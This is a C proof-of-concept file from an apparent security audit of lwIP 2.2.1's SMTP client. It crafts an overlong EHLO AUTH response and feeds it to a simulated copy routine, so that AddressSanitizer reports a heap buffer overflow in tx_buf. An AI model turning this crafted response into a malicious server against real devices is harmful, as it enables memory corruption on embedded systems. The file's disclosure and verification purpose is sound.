/*
 * POC for Findings 125, 126, 127, 134 - SMTP tx_buf overflow in lwIP 2.2.1
 *
 * File: src/apps/smtp/smtp.c, line 1065
 *   u16_t copied = pbuf_copy_partial(s->p, s->tx_buf, (u16_t)(crlf - auth), auth);
 * Line 1068:
 *   s->tx_buf[copied] = 0;
 *
 * tx_buf is SMTP_TX_BUF_LEN+1 = 256 bytes (255 usable + NUL). The copy
 * length (crlf - auth) comes directly from the distance between "AUTH "
 * and "\r\n" in a server response. A malicious SMTP server can send
 * an arbitrarily long AUTH capabilities line, causing a copy of up to
 * 65535 bytes into a 255-byte buffer.
 *
 * Compile:
 *   cc -fsanitize=address -g -o poc_125_smtp_overflow poc_125_smtp_overflow.c
 * Run:
 *   ./poc_125_smtp_overflow
 *
 * Expected: ASan reports heap-buffer-overflow on the memcpy into tx_buf.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

typedef uint8_t  u8_t;
typedef uint16_t u16_t;

#define SMTP_TX_BUF_LEN 255
#define SMTP_KEYWORD_AUTH_LEN 5

struct smtp_session {
    char tx_buf[SMTP_TX_BUF_LEN + 1];
};

/*
 * Simulate pbuf_copy_partial: copies 'len' bytes from 'src' at offset
 * 'offset' into 'dst'. Returns number of bytes copied.
 */
static u16_t pbuf_copy_partial_sim(const u8_t *src, u16_t src_len,
                                   void *dst, u16_t len, u16_t offset)
{
    if (offset >= src_len)
        return 0;
    u16_t avail = src_len - offset;
    u16_t to_copy = (len < avail) ? len : avail;
    memcpy(dst, src + offset, to_copy);
    return to_copy;
}

/*
 * Simulate smtp_prepare_auth_or_mail's vulnerable code path.
 *
 * The real code does:
 *   auth = pbuf_strstr(s->p, "AUTH ");
 *   crlf = pbuf_memfind(s->p, "\r\n", 2, auth);
 *   copied = pbuf_copy_partial(s->p, s->tx_buf, (crlf - auth), auth);
 *   s->tx_buf[copied] = 0;
 *
 * No bounds check against SMTP_TX_BUF_LEN.
 */
static void simulate_smtp_parse(struct smtp_session *s,
                                const u8_t *response, u16_t response_len)
{
    /* Find "AUTH " in the response */
    const char *auth_str = "AUTH ";
    const char *found = strstr((const char *)response, auth_str);
    if (!found) {
        printf("[-] AUTH keyword not found\n");
        return;
    }
    u16_t auth = (u16_t)(found - (const char *)response);

    /* Find "\r\n" after auth */
    const char *crlf_str = strstr(found, "\r\n");
    if (!crlf_str) {
        printf("[-] CRLF not found\n");
        return;
    }
    u16_t crlf = (u16_t)(crlf_str - (const char *)response);

    u16_t copy_len = (u16_t)(crlf - auth);

    printf("[*] AUTH found at offset %u\n", auth);
    printf("[*] CRLF found at offset %u\n", crlf);
    printf("[*] Copy length: %u bytes\n", copy_len);
    printf("[*] tx_buf capacity: %d bytes\n", SMTP_TX_BUF_LEN);

    if (copy_len > SMTP_TX_BUF_LEN) {
        printf("[!] OVERFLOW: will copy %u bytes into %d-byte buffer!\n",
               copy_len, SMTP_TX_BUF_LEN);
    }

    /* VULNERABLE: no bounds check on copy_len vs SMTP_TX_BUF_LEN */
    u16_t copied = pbuf_copy_partial_sim(response, response_len,
                                         s->tx_buf, copy_len, auth);

    /* VULNERABLE: if copied > SMTP_TX_BUF_LEN, this writes past the buffer */
    s->tx_buf[copied] = 0;

    printf("[!] Copied %u bytes + NUL terminator into tx_buf\n", copied);
}

int main(void)
{
    printf("[*] SMTP tx_buf overflow POC (Findings 125, 126, 127, 134)\n");
    printf("[*] tx_buf size: %d + 1 bytes\n\n", SMTP_TX_BUF_LEN);

    /*
     * Craft a malicious SMTP EHLO response with an extremely long AUTH line.
     * Real SMTP servers send something like:
     *   250-AUTH PLAIN LOGIN\r\n
     *
     * Our malicious server sends:
     *   250-AUTH PLAIN LOGIN <500 bytes of padding>\r\n
     */
    const char *prefix = "250-SIZE 1000000\r\n250-AUTH ";
    const char *suffix = "\r\n250 OK\r\n";
    size_t padding_len = 500; /* enough to overflow 255-byte tx_buf */

    size_t total_len = strlen(prefix) + padding_len + strlen(suffix);
    u8_t *response = (u8_t *)malloc(total_len + 1);
    if (!response) {
        fprintf(stderr, "malloc failed\n");
        return 1;
    }

    /* Build the response */
    size_t pos = 0;
    memcpy(response + pos, prefix, strlen(prefix));
    pos += strlen(prefix);

    /* Fill padding with repeated characters to look like auth methods */
    for (size_t i = 0; i < padding_len; i++) {
        response[pos + i] = 'A' + (i % 26);
    }
    pos += padding_len;

    memcpy(response + pos, suffix, strlen(suffix));
    pos += strlen(suffix);
    response[pos] = '\0';

    printf("[*] Malicious SMTP response length: %zu bytes\n", pos);

    struct smtp_session *s = (struct smtp_session *)calloc(1, sizeof(*s));
    if (!s) {
        fprintf(stderr, "calloc failed\n");
        free(response);
        return 1;
    }

    printf("[*] Triggering vulnerable code path...\n\n");
    simulate_smtp_parse(s, response, (u16_t)pos);

    free(s);
    free(response);
    return 0;
}
